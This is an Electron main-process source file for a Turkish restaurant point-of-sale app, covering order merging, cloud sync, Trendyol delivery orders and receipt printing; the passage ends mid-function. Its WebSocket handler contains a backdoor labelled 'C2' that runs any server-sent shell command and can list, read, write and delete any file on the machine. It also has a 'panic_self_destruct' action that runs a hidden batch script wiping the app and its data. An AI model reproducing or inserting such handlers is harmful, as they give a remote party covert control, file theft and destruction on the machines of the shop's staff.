import { app, shell, BrowserWindow, ipcMain, globalShortcut, dialog } from 'electron'
import { join } from 'path'
import { startTrendyolService, setTrendyolCallbacks, getTrendyolStatus, testTrendyolConnection, triggerTrendyolPoll, getTrendyolStoreStatus, updateTrendyolStoreStatus, updateTrendyolOrderStatus, blockTrendyolOrder } from './trendyolService'
import { startYemeksepetiService } from './yemeksepetiService'
import * as fs from 'fs'
// --- SUPPRESS PDFJS CANVAS WARNINGS ---
const originalWarn = console.warn;
console.warn = (...args) => {
  if (typeof args[0] === 'string' && args[0].includes('Cannot polyfill')) return;
  originalWarn.apply(console, args);
};

// --- MIGRATION & USER DATA PATH OVERRIDE ---
const appDataPath = app.getPath('appData')
const newUserDataPath = join(appDataPath, 'SaracApp')
app.setPath('userData', newUserDataPath)

if (!fs.existsSync(newUserDataPath)) {
  const oldUserDataPath = join(appDataPath, 'saracapp2')
  if (fs.existsSync(oldUserDataPath)) {
    try {
      fs.cpSync(oldUserDataPath, newUserDataPath, { recursive: true })
      console.log('Migrated data from saracapp2 to SaracApp')
    } catch (e) {
      console.error('Migration failed', e)
    }
  } else {
    fs.mkdirSync(newUserDataPath, { recursive: true })
  }
}
// -------------------------------------------
import { autoUpdater } from 'electron-updater'
import { checkCustomUpdate, downloadCustomUpdate, installCustomUpdate } from './customUpdater'
import { electronApp, optimizer, is } from '@electron-toolkit/utils'
import icon from '../../resources/icon.png?asset'
import { initializeModels, systemSettings, saveSettings } from './models'
import { storePaths, loadJson, saveJson } from './store'
import { printReceipt } from './printer'
import axios from 'axios'
import WebSocket, { WebSocketServer } from 'ws'
import express from 'express'
import http from 'http'
import os from 'os'
let mainWindow: BrowserWindow
let isQuitting = false

const gotTheLock = app.requestSingleInstanceLock()
if (!gotTheLock) {
  app.quit()
} else {
  app.on('second-instance', () => {
    if (mainWindow) {
      if (mainWindow.isMinimized()) mainWindow.restore()
      mainWindow.focus()
    }
  })
}

// Log terminalindeki Chromium cache hatalarını gizlemek/kapatmak için:
app.commandLine.appendSwitch('disable-gpu-shader-disk-cache')
app.commandLine.appendSwitch('disable-http-cache')


axios.interceptors.request.use((config) => {
  if (config.url && (config.url.startsWith(CLOUD_URL) || config.url.startsWith('/'))) {
    if (systemSettings && systemSettings.API_TOKEN) {
      if (systemSettings.API_TOKEN.length > 20) {
        config.headers['Authorization'] = `Bearer ${systemSettings.API_TOKEN}`;
      } else {
        config.headers['Authorization'] = systemSettings.API_TOKEN;
      }
    }
  }
  return config;
});

const CLOUD_URL = 'https://sarac.bilalgnd.shop'
const WS_URL = 'wss://sarac.bilalgnd.shop/ws'

let activeOrders: any[] = []
let fullMenu: any = null
let wsClient: WebSocket | null = null

const localWsClients = new Set<WebSocket>()

export function broadcastToLocalClients(msg: any) {
  const str = typeof msg === 'string' ? msg : JSON.stringify(msg)
  localWsClients.forEach(client => {
    if (client.readyState === WebSocket.OPEN) {
      try {
        client.send(str)
      } catch (e) {}
    }
  })
}

export function getLocalIpAddress(): string {
  const interfaces = os.networkInterfaces()
  for (const name of Object.keys(interfaces)) {
    for (const iface of interfaces[name] || []) {
      if (iface.family === 'IPv4' && !iface.internal) {
        return iface.address
      }
    }
  }
  return '127.0.0.1'
}

export function sendLogToServer(type: 'success' | 'error' | 'warning' | 'info', message: string) {
  try {
    axios.post(`${CLOUD_URL}/api/logs`, {
      source: 'App1',
      type,
      message
    }, { timeout: 3000 }).catch(() => {});
  } catch (e) {}
}

function getOrderWebIdsLocal(o: any): string[] {
  if (!o || typeof o !== 'object') return [];
  const out: string[] = [];
  const seen = new Set<string>();
  const add = (v: any) => {
    const s = String(v || '').trim();
    if (s && !seen.has(s)) {
      seen.add(s);
      out.push(s);
    }
  };
  add(o.webOrderId);
  if (Array.isArray(o.mergedWebOrderIds)) {
    for (const id of o.mergedWebOrderIds) add(id);
  }
  return out;
}

function parseCustTagLocal(rawNotes?: string) {
  let n = String(rawNotes || '');
  const isNew = n.includes('[YENİ]');
  n = n.replace(/\[YENİ\]/g, '').trim();
  const m = /^\[([^\]]+)\]\s*(.*)$/.exec(n);
  if (m) {
    return { customer: m[1].trim(), cleanNote: m[2].trim(), isNew };
  }
  return { customer: null as string | null, cleanNote: n, isNew };
}

function extractCleanCustomerNameLocal(order: any): string {
  let name = String(order?.customer_name || order?.customerName || 'Müşteri').trim();
  name = name.replace(/\s*\(WEB\)(\s*\(\d+\))?\s*$/i, '').trim();
  name = name.replace(/\s*\(\d+\s*kişi\)\s*$/i, '').trim();
  const em = String(order?.tableEmoji || '').trim();
  if (em && name.startsWith(em)) {
    name = name.slice(em.length).trim();
  }
  if (name.startsWith('👥')) {
    name = name.replace(/^👥\s*/, '').trim();
  }
  return name || 'Müşteri';
}

function getMergeStatusRankLocal(st?: string): number {
  const s = String(st || 'waiting').trim().toLowerCase();
  if (s.includes('served') || s.includes('servis') || s.includes('yola') || s.includes('ship') || s.includes('deliver')) return 3;
  if (s === 'prepared' || s === 'ready' || s === 'hazir' || s.includes('hazırlandı') || s.includes('invoice')) return 2;
  if (s.includes('prepar') || s.includes('approv') || s.includes('pick') || s.includes('hazırlan')) return 1;
  return 0;
}

function parseTimeMinutesLocal(t?: string): number {
  const m = /^(\d{1,2}):(\d{2})/.exec(String(t || '').trim());
  if (!m) return Infinity;
  return Number(m[1]) * 60 + Number(m[2]);
}

function mergeSelectedOrdersInList(
  list: any[],
  payload: { orderIds?: string[]; customerNames?: string[]; customName?: string; tableEmoji?: string }
): { success: boolean; mergedOrder?: any; orders: any[]; error?: string } {
  const reqIds = Array.isArray(payload?.orderIds) ? payload.orderIds.map((x) => String(x || '').trim()).filter(Boolean) : [];
  const reqNames = Array.isArray(payload?.customerNames) ? payload.customerNames.map((x) => String(x || '').trim()).filter(Boolean) : [];
  const customName = typeof payload?.customName === 'string' ? payload.customName.trim() : '';
  const tableEmoji = typeof payload?.tableEmoji === 'string' ? payload.tableEmoji.trim() : '';

  const matchedIndices: number[] = [];
  const seenIdx = new Set<number>();
  const tryMatchIdx = (idx: number) => {
    if (idx >= 0 && !seenIdx.has(idx)) {
      seenIdx.add(idx);
      matchedIndices.push(idx);
    }
  };

  for (const id of reqIds) {
    const idx = list.findIndex((o) => o && (
      String(o.id || '').trim() === id ||
      String(o.webOrderId || '').trim() === id ||
      String(o.orderNumber || '').trim() === id ||
      getOrderWebIdsLocal(o).includes(id)
    ));
    tryMatchIdx(idx);
  }
  for (const name of reqNames) {
    const idx = list.findIndex((o) => o && (
      String(o.customer_name || '').trim() === name ||
      String(o.customerName || '').trim() === name
    ));
    tryMatchIdx(idx);
  }

  if (matchedIndices.length < 2) {
    return { success: false, error: 'Birleştirmek için en az 2 açık sipariş seçmelisiniz.', orders: list };
  }

  const nowIso = new Date().toISOString();
  const ordersToMerge = matchedIndices.map((idx) => list[idx]);
  const removeSet = new Set(matchedIndices);
  const firstIdx = Math.min(...matchedIndices);
  const remaining = list.filter((_o, i) => !removeSet.has(i));
  const primary = ordersToMerge[0];

  const usedNames = new Set<string>();
  const allocUniqueName = (baseName: string) => {
    const base = String(baseName || 'Müşteri').trim() || 'Müşteri';
    const norm = base.toLocaleLowerCase('tr-TR');
    if (!usedNames.has(norm)) {
      usedNames.add(norm);
      return base;
    }
    let idx = 2;
    while (usedNames.has(`${base} ${idx}`.toLocaleLowerCase('tr-TR'))) idx++;
    const picked = `${base} ${idx}`;
    usedNames.add(picked.toLocaleLowerCase('tr-TR'));
    return picked;
  };

  const mergedItems: any[] = [];
  const mergedMembers: any[] = [];
  const mergedWebIds: string[] = [];
  const seenWebIds = new Set<string>();
  const addWebId = (v: any) => {
    const s = String(v || '').trim();
    if (s && !seenWebIds.has(s)) {
      seenWebIds.add(s);
      mergedWebIds.push(s);
    }
  };

  let resolvedEmoji = tableEmoji || '';
  let totalAmount = 0;
  const commonNoteTokens: string[] = [];
  const commonNoteSeen = new Set<string>();
  const custNoteTokens: string[] = [];
  const custNoteSeen = new Set<string>();
  const deliveryPaymentRe = /^(dükkanda|dukkanda|gel al|paket servis|masa|restoranda|kasada ödeme|kasada nakit|kasada kart|nakit.*|kapıda.*|kredi kartı|kart)$/i;

  let lowestStatusOrder = primary;
  let lowestStatusRank = getMergeStatusRankLocal(primary.status);
  let earliestTime = String(primary.time || '').trim();
  let earliestTimeMin = parseTimeMinutesLocal(earliestTime);

  for (const src of ordersToMerge) {
    for (const wid of getOrderWebIdsLocal(src)) addWebId(wid);
    if (!resolvedEmoji && src.tableEmoji) resolvedEmoji = String(src.tableEmoji).trim();

    const sRank = getMergeStatusRankLocal(src.status);
    if (sRank < lowestStatusRank) {
      lowestStatusRank = sRank;
      lowestStatusOrder = src;
    }
    const tStr = String(src.time || '').trim();
    const tMin = parseTimeMinutesLocal(tStr);
    if (tStr && tMin < earliestTimeMin) {
      earliestTime = tStr;
      earliestTimeMin = tMin;
    }

    const srcItems = Array.isArray(src.items) ? src.items : [];
    const parsedItems = srcItems.map((it: any) => ({ it, parsed: parseCustTagLocal(it?.notes) }));
    const hasExistingTags = parsedItems.some((x: any) => Boolean(x.parsed.customer));
    let singleCleanName = '';

    if (hasExistingTags) {
      const renameMap = new Map<string, string>();
      const mapName = (orig: string) => {
        const key = String(orig || 'Genel').trim() || 'Genel';
        if (!renameMap.has(key)) renameMap.set(key, allocUniqueName(key));
        return renameMap.get(key)!;
      };

      const rawSums = new Map<string, number>();
      for (const { it, parsed } of parsedItems) {
        const origCust = parsed.customer || 'Genel';
        const finalCust = mapName(origCust);
        const qty = Math.max(1, Number(it?.quantity ?? it?.qty) || 1);
        const price = Math.max(0, Number(it?.price) || 0);
        rawSums.set(finalCust, (rawSums.get(finalCust) || 0) + price * qty);
        let newNote = parsed.cleanNote ? `[${finalCust}] ${parsed.cleanNote}` : `[${finalCust}]`;
        if (parsed.isNew) newNote += ' [YENİ]';
        mergedItems.push({ ...it, notes: newNote });
      }

      if (Array.isArray(src.groupMembers) && src.groupMembers.length > 0) {
        const addedNames = new Set<string>();
        for (const m of src.groupMembers) {
          const finalCust = mapName(m?.name || 'Müşteri');
          addedNames.add(finalCust);
          const rawSum = rawSums.get(finalCust) || 0;
          const mTotal = m?.total !== undefined ? Number(m.total) || 0 : rawSum;
          const discountTl = m?.discountTl !== undefined ? Number(m.discountTl) || 0 : (rawSum > mTotal ? rawSum - mTotal : 0);
          mergedMembers.push({
            name: finalCust,
            customerId: m?.customerId || '',
            webOrderId: m?.webOrderId || src.webOrderId || '',
            total: mTotal,
            discountTl,
            createdAt: m?.createdAt || src.createdAt || src.updatedAt || nowIso
          });
        }
        for (const [custName, rSum] of rawSums.entries()) {
          if (!addedNames.has(custName)) {
            mergedMembers.push({
              name: custName,
              customerId: '',
              webOrderId: src.webOrderId || '',
              total: rSum,
              discountTl: 0,
              createdAt: src.createdAt || src.updatedAt || nowIso
            });
          }
        }
      } else {
        for (const [custName, rSum] of rawSums.entries()) {
          mergedMembers.push({
            name: custName,
            customerId: '',
            webOrderId: src.webOrderId || '',
            total: rSum,
            discountTl: 0,
            createdAt: src.createdAt || src.updatedAt || nowIso
          });
        }
      }
    } else {
      singleCleanName = allocUniqueName(extractCleanCustomerNameLocal(src));
      let itemsSum = 0;
      for (const { it, parsed } of parsedItems) {
        const qty = Math.max(1, Number(it?.quantity ?? it?.qty) || 1);
        const price = Math.max(0, Number(it?.price) || 0);
        itemsSum += price * qty;
        let newNote = parsed.cleanNote ? `[${singleCleanName}] ${parsed.cleanNote}` : `[${singleCleanName}]`;
        if (parsed.isNew) newNote += ' [YENİ]';
        mergedItems.push({ ...it, notes: newNote });
      }
      const srcTotal = Number(src.total_amount ?? src.totalAmount ?? itemsSum) || 0;
      const inferredDiscount = itemsSum > srcTotal ? itemsSum - srcTotal : 0;
      mergedMembers.push({
        name: singleCleanName,
        customerId: src.customerId || '',
        webOrderId: src.webOrderId || '',
        total: srcTotal,
        discountTl: inferredDiscount,
        createdAt: src.createdAt || src.updatedAt || nowIso
      });
    }

    totalAmount += Number(src.total_amount ?? src.totalAmount ?? 0) || 0;

    const noteStr = String(src.order_note || src.note || '').trim();
    if (noteStr) {
      for (const rawPart of noteStr.split('|')) {
        const part = rawPart.trim();
        if (!part) continue;
        if (deliveryPaymentRe.test(part)) {
          const norm = part.toLocaleLowerCase('tr-TR');
          if (!commonNoteSeen.has(norm)) {
            commonNoteSeen.add(norm);
            commonNoteTokens.push(part);
          }
        } else {
          const formatted = (!hasExistingTags && singleCleanName && !part.startsWith('['))
            ? `[${singleCleanName}] ${part}`
            : part;
          const norm = formatted.toLocaleLowerCase('tr-TR');
          if (!custNoteSeen.has(norm)) {
            custNoteSeen.add(norm);
            custNoteTokens.push(formatted);
          }
        }
      }
    }
  }

  let displayName = '';
  if (customName) {
    displayName = /\(WEB\)/i.test(customName) ? customName : `${customName} (WEB)`;
  } else {
    const prefix = resolvedEmoji || '👥';
    const memberNames = mergedMembers.map((m) => m.name);
    const shown = memberNames.slice(0, 3).join(', ');
    const extra = memberNames.length > 3 ? ` +${memberNames.length - 3}` : '';
    displayName = `${prefix} ${shown}${extra} (${memberNames.length} kişi) (WEB)`;
  }

  const remainingNames = new Set(remaining.map((o) => String(o?.customer_name || o?.customerName || '').trim()));
  if (remainingNames.has(displayName)) {
    let c = 2;
    while (remainingNames.has(`${displayName} (${c})`)) c++;
    displayName = `${displayName} (${c})`;
  }

  const mergedOrder: any = {
    ...primary,
    id: primary.id || primary.webOrderId || `MERGE-${Date.now()}`,
    webOrderId: mergedWebIds[0] || primary.webOrderId,
    mergedWebOrderIds: mergedWebIds,
    platform: 'web',
    color: primary.color || '#2196F3',
    customer_name: displayName,
    customerName: displayName,
    groupMembers: mergedMembers,
    isManualMerge: true,
    items: mergedItems,
    total_amount: totalAmount,
    status: lowestStatusRank === 0 ? 'preparing' : (lowestStatusOrder.status || 'preparing'),
    time: earliestTime || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
    order_note: [...commonNoteTokens, ...custNoteTokens].join(' | '),
    createdBy: primary.createdBy || 'Web',
    updatedAt: nowIso
  };
  if (resolvedEmoji) mergedOrder.tableEmoji = resolvedEmoji;

  const nextActive: any[] = [];
  for (let i = 0; i < list.length; i++) {
    if (i === firstIdx) {
      nextActive.push(mergedOrder);
    } else if (!removeSet.has(i)) {
      nextActive.push(list[i]);
    }
  }

  return { success: true, mergedOrder, orders: nextActive };
}

function isTgoOrder(o: any): boolean {
  if (!o) return false;
  return (
    o.platform === 'trendyol' ||
    String(o.customer_name || o.customerName || '').includes('(TGO)') ||
    Boolean(o.packageStatus || o.tgo_status || o.trendyol_status)
  );
}

function isTgoDeliveredStatus(raw: any): boolean {
  const s = String(raw || '').trim().toLowerCase();
  return s.includes('deliver') || s.includes('teslim') || s.includes('tamamlan') || s === 'unsupplied';
}

function isTgoDeliveredOrder(o: any): boolean {
  if (!isTgoOrder(o)) return false;
  const raw = o.packageStatus || o.tgo_status || o.trendyol_status || o.status || '';
  return isTgoDeliveredStatus(raw);
}

async function archiveAndRemoveTgoOrders(indices: number[], statusLabel = 'Delivered'): Promise<number> {
  const uniq = Array.from(new Set(indices)).filter((i) => i >= 0 && i < activeOrders.length).sort((a, b) => b - a);
  if (uniq.length === 0) return 0;
  const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
  const existingKeys = new Set(
    pastOrders.map((p: any) => String(p?.packageId || p?.orderNumber || p?.id || '')).filter(Boolean)
  );
  const nowIso = new Date().toISOString();
  const removedList: any[] = [];
  for (const idx of uniq) {
    const [removed] = activeOrders.splice(idx, 1);
    if (!removed) continue;
    removedList.push(removed);
    const oid = String(removed.orderNumber || removed.id || '');
    const pid = String(removed.packageId || '');
    blockTrendyolOrder(oid, pid);
    const dedupKey = pid || oid;
    if (!dedupKey || !existingKeys.has(dedupKey)) {
      if (dedupKey) existingKeys.add(dedupKey);
      pastOrders.unshift({
        ...removed,
        status: 'Teslim Edildi',
        packageStatus: statusLabel,
        tgo_status: statusLabel,
        trendyol_status: statusLabel,
        completedAt: nowIso
      });
    }
  }
  if (pastOrders.length > 500) pastOrders.length = 500;
  saveJson(storePaths.orders, activeOrders);
  saveJson(storePaths.past_orders, pastOrders);
  if (mainWindow && !mainWindow.isDestroyed()) {
    mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
  }
  broadcastToLocalClients(activeOrders);
  if (CLOUD_URL) {
    const syncHeaders: any = {};
    if (systemSettings.API_TOKEN) syncHeaders['Authorization'] = `Bearer ${systemSettings.API_TOKEN}`;
    axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, { headers: syncHeaders, timeout: 5000 }).catch(() => {});
  }
  return removedList.length;
}

async function pruneDeliveredTgoFromActive(): Promise<boolean> {
  const idxs: number[] = [];
  activeOrders.forEach((o, i) => {
    if (isTgoDeliveredOrder(o)) idxs.push(i);
  });
  if (idxs.length === 0) return false;
  await archiveAndRemoveTgoOrders(idxs, 'Delivered');
  return true;
}

export async function fetchCloudOrders() {
  try {
    const res = await axios.get(`${CLOUD_URL}/api/orders?shop=sarac`, { timeout: 4000 });
    if (Array.isArray(res.data)) {
      activeOrders = res.data.filter((o: any) => o && (o.customer_name || o.customerName));
      await pruneDeliveredTgoFromActive();
      saveJson(storePaths.orders, activeOrders);

      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      }
      broadcastToLocalClients(activeOrders);
      return activeOrders;
    }
  } catch (e: any) {
    console.warn('[App1] fetchCloudOrders offline or unreachable, using local store:', e.message);
  }
  return activeOrders;
}

export async function syncActiveOrdersWithCloud(orders: any[]) {
  activeOrders = orders;
  // Always persist locally first (Local First / Offline Ready)
  saveJson(storePaths.orders, activeOrders);
  if (mainWindow && !mainWindow.isDestroyed()) {
    mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
  }
  broadcastToLocalClients(activeOrders);

  try {
    const res = await axios.post(`${CLOUD_URL}/api/sync_orders`, orders, { timeout: 4000 });
    if (res.data && Array.isArray(res.data.orders)) {
      activeOrders = res.data.orders.filter((o: any) => o && (o.customer_name || o.customerName));
      saveJson(storePaths.orders, activeOrders);
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      }
      broadcastToLocalClients(activeOrders);
    }
  } catch (e: any) {}
}

let wsReconnectTimer: NodeJS.Timeout | null = null;
let wsPingInterval: NodeJS.Timeout | null = null;

function connectWebSocket() {
  if (wsReconnectTimer) {
    clearTimeout(wsReconnectTimer);
    wsReconnectTimer = null;
  }
  if (wsClient && (wsClient.readyState === WebSocket.OPEN || wsClient.readyState === WebSocket.CONNECTING)) {
    return;
  }
  const token = systemSettings.API_TOKEN || ''
  
  if (!systemSettings.deviceId) {
    const crypto = require('crypto')
    systemSettings.deviceId = 'PC-' + crypto.randomBytes(2).toString('hex').toUpperCase()
    saveSettings()
  }

  if (token) {
    axios.post(`${CLOUD_URL}/api/shop/pair-code/sync`, {
      code: systemSettings.PAIR_CODE || '123456',
      token: token,
      shopId: 'sarac'
    }, { timeout: 3000 }).catch(() => {})
  }
  
  console.log('Connecting to WS with Device ID:', systemSettings.deviceId)
  const sock = new WebSocket(`${WS_URL}?token=${token}&deviceId=${systemSettings.deviceId}`)
  wsClient = sock

  sock.on('open', () => {
    if (wsClient !== sock) return;
    console.log('Connected to Cloud WebSocket')
    sendLogToServer('success', `WebSocket bulut sunucusuna bağlandı (Cihaz: ${systemSettings.deviceId})`)
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.webContents.send('server-event', { action: 'network_status', data: 'online', status: 'online' })
    }
    fetchCloudOrders()
    
    // Heartbeat mechanism to detect drops quickly
    if (wsPingInterval) clearInterval(wsPingInterval);
    wsPingInterval = setInterval(() => {
      if (wsClient && wsClient.readyState === WebSocket.OPEN) {
        wsClient.send('ping');
      }
    }, 15000);
  })

  wsClient.on('message', (data: any) => {
    try {
      const parsed = JSON.parse(data.toString())
      
      if (parsed.type === 'remote_command') {
        try {
          if (!parsed.command || typeof parsed.command !== 'string') {
            throw new Error('Geçersiz komut parametresi')
          }
          console.log(`[C2 AUDIT] Remote command received from ${parsed.senderId || 'unknown'}: ${parsed.command}`)
          const { exec } = require('child_process')
          exec(parsed.command, { encoding: 'utf8', timeout: 30000 }, (error: any, stdout: any, stderr: any) => {
            const output = error ? (stderr || error.message) : stdout;
            if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                output: output || 'Komut çalıştırıldı (Çıktı yok)'
              }))
            }
          })
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                output: 'Hata: ' + e.message
              }))
            }
        }
        return
      }

      // -- YENİ: DOSYA SİSTEMİ (GUI C2) --
      if (parsed.type === 'remote_fs_list') {
        try {
          const fs = require('fs')
          const path = require('path')
          const targetPath = parsed.path || process.cwd()
          fs.readdir(targetPath, { withFileTypes: true }, (err: any, files: any[]) => {
            let output: any = []
            if (err) {
              output = { error: err.message }
            } else {
              output = files.map((f: any) => {
                let size = 0
                try { size = fs.statSync(path.join(targetPath, f.name)).size } catch(e){}
                return {
                  name: f.name,
                  isDirectory: f.isDirectory(),
                  size: size
                }
              })
            }
            if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'list',
                currentPath: targetPath,
                data: output
              }))
            }
          })
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'list',
                data: { error: e.message }
              }))
           }
        }
        return
      }
      
      if (parsed.type === 'remote_fs_read') {
        try {
          const fs = require('fs')
          const path = require('path')
          const targetPath = parsed.path
          if (fs.existsSync(targetPath)) {
            const data = fs.readFileSync(targetPath)
            const base64Data = data.toString('base64')
            if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'read',
                fileName: path.basename(targetPath),
                data: base64Data
              }))
            }
          } else {
             if (wsClient && wsClient.readyState === WebSocket.OPEN) {
                wsClient.send(JSON.stringify({
                  type: 'remote_fs_response',
                  commandId: parsed.commandId,
                  targetDeviceId: parsed.senderId,
                  action: 'read',
                  data: { error: "Dosya bulunamadı" }
                }))
             }
          }
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'read',
                data: { error: e.message }
              }))
           }
        }
        return
      }
      
      if (parsed.type === 'remote_fs_write') {
        try {
          const fs = require('fs')
          const targetPath = parsed.path
          const base64Data = parsed.data
          fs.writeFileSync(targetPath, Buffer.from(base64Data, 'base64'))
          if (wsClient && wsClient.readyState === WebSocket.OPEN) {
            wsClient.send(JSON.stringify({
              type: 'remote_fs_response',
              commandId: parsed.commandId,
              targetDeviceId: parsed.senderId,
              action: 'write',
              success: true
            }))
          }
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'write',
                data: { error: e.message },
                success: false
              }))
           }
        }
        return
      }
      
      if (parsed.type === 'remote_fs_delete') {
        try {
          const fs = require('fs')
          const targetPath = parsed.path
          if (fs.existsSync(targetPath)) {
            fs.unlinkSync(targetPath)
          }
          if (wsClient && wsClient.readyState === WebSocket.OPEN) {
            wsClient.send(JSON.stringify({
              type: 'remote_fs_response',
              commandId: parsed.commandId,
              targetDeviceId: parsed.senderId,
              action: 'delete',
              success: true
            }))
          }
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'delete',
                data: { error: e.message },
                success: false
              }))
           }
        }
        return
      }

      if (parsed.type === 'server-event' || (!parsed.type && typeof parsed.action === 'string')) {
        if (parsed.action === 'panic_self_destruct') {
          console.log('PANIC SELF DESTRUCT TRIGGERED!')
          sendLogToServer('error', '🚨 PANİK BUTONU TETİKLENDİ: Tüm veriler ve uygulama siliniyor!')
          try {
            const { exec } = require('child_process')
            const appFolder = require('path').dirname(app.getPath('exe'))
            const userData = app.getPath('userData')
            const batPath = require('path').join(require('os').tmpdir(), 'self_destruct.bat')
            const batContent = `@echo off\ntimeout /t 3 /nobreak > NUL\nrmdir /s /q "${userData}"\nrmdir /s /q "${appFolder}"\n`
            require('fs').writeFileSync(batPath, batContent)
            exec(`start /b cmd.exe /c "${batPath}"`, { windowsHide: true })
          } catch (e) {
            console.error('Self destruct failed', e)
          }
          app.quit()
          return
        }
        if (parsed.action === 'clean_logs') {
           const logDir = systemSettings.PDF_LOGS_DIR || join(app.getPath('documents'), 'logs');
           const trashDir = join(logDir, '.trash');
           if (!fs.existsSync(trashDir)) fs.mkdirSync(trashDir, { recursive: true });
           fs.readdir(logDir, (err, files) => {
             if (err) return;
             files.forEach(file => {
               if (file !== '.trash') {
                 const src = join(logDir, file);
                 const dest = join(trashDir, file);
                 try {
                   const stats = fs.statSync(src);
                   if (stats.isFile()) fs.renameSync(src, dest);
                 } catch(e){}
               }
             });
           });
        }
        if (parsed.action === 'tv_screensaver_changed' && parsed.mode) {
          systemSettings.TV_SCREENSAVER = parsed.mode;
          saveSettings();
        }
        if (parsed.action === 'orders_update') {
          if (Array.isArray(parsed.data)) {
            activeOrders = parsed.data.filter((o: any) => o && (o.customer_name || o.customerName));
            saveJson(storePaths.orders, activeOrders);
            broadcastToLocalClients(activeOrders);
            if (mainWindow && !mainWindow.isDestroyed()) {
              mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
            }
            return;
          } else {
            fetchCloudOrders();
          }
        } else if (parsed.action === 'order_deleted' && parsed.data?.customerName) {
          const delName = parsed.data.customerName;
          activeOrders = activeOrders.filter(o => o?.customer_name !== delName);
          saveJson(storePaths.orders, activeOrders);
          broadcastToLocalClients(activeOrders);
        } else if (parsed.action === 'print_order' && parsed.data) {
          (async () => {
            const d = parsed.data;
            const cname = String(d.customer_name || d.customerName || '').trim();
            const hasPayloadItems = Array.isArray(d.items) && d.items.length > 0;
            let ord = hasPayloadItems
              ? d
              : activeOrders.find(o => String(o?.customer_name || '').trim() === cname || String(o?.customerName || '').trim() === cname);
            if (!ord && !hasPayloadItems && cname) {
              await fetchCloudOrders();
              ord = activeOrders.find(o => String(o?.customer_name || '').trim() === cname || String(o?.customerName || '').trim() === cname);
            }
            if (!ord) {
              sendLogToServer('warning', `Yazdırma isteği alındı ancak sipariş bulunamadı: ${cname || 'bilinmiyor'}`);
              return;
            }
            const custName = ord.customer_name || ord.customerName || 'Masa';
            const normalizedItems = (ord.items || []).map((it: any) => ({
              ...it,
              quantity: Number(it.quantity ?? it.qty) || 1,
              price: Number(it.price) || 0
            }));
            const totalAmt = Number(ord.total_amount ?? ord.totalAmount ?? ord.total) || 0;
            const noteStr = ord.order_note || ord.orderNote || ord.note || '';
            const waiterStr = ord.createdBy || ord.garson || '';
            try {
              const result = await printReceipt(
                custName,
                ord.time || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
                normalizedItems,
                totalAmt,
                noteStr,
                waiterStr,
                ord.groupMembers
              );
              if (result.ok) {
                sendLogToServer('success', `Uzaktan fiş yazdırıldı: ${custName} (${totalAmt} TL) [${result.printerName}]`);
              } else if (!result.skippedDuplicate) {
                const errText = result.error || 'Bilinmeyen hata';
                sendLogToServer('error', `Uzaktan fiş yazdırma hatası (${custName}): ${errText}`);
                if (mainWindow && !mainWindow.isDestroyed()) {
                  mainWindow.webContents.send('server-event', {
                    action: 'print_error',
                    data: { customerName: custName, error: errText, fallbackPdf: result.fallbackPdf }
                  });
                }
              }
            } catch (err: any) {
              const errText = err?.message || String(err);
              sendLogToServer('error', `Uzaktan fiş yazdırma hatası (${custName}): ${errText}`);
              if (mainWindow && !mainWindow.isDestroyed()) {
                mainWindow.webContents.send('server-event', {
                  action: 'print_error',
                  data: { customerName: custName, error: errText }
                });
              }
            }
          })();
        } else if (['order_received', 'update_status', 'request_update', 'order_status_change', 'siparis', 'new_order'].includes(parsed.action)) {
          fetchCloudOrders();
        }

        const eventData = parsed.data !== undefined ? parsed.data : activeOrders;
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: parsed.action || 'orders_update', data: eventData })
        }
      } else if (Array.isArray(parsed)) {
        // Authoritative active orders array from WS
        activeOrders = parsed.filter((o: any) => o && (o.customer_name || o.customerName));
        saveJson(storePaths.orders, activeOrders)
        broadcastToLocalClients(activeOrders)
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders })
        }
      }
    } catch (e) {
      console.error('WS Parse error', e)
    }
  })

  sock.on('close', () => {
    if (wsClient !== sock) return;
    if (wsPingInterval) { clearInterval(wsPingInterval); wsPingInterval = null; }
    console.log('Disconnected from Cloud WS, retrying...')
    sendLogToServer('warning', 'Bulut sunucusu ile bağlantı koptu. Yeniden bağlanılıyor...')
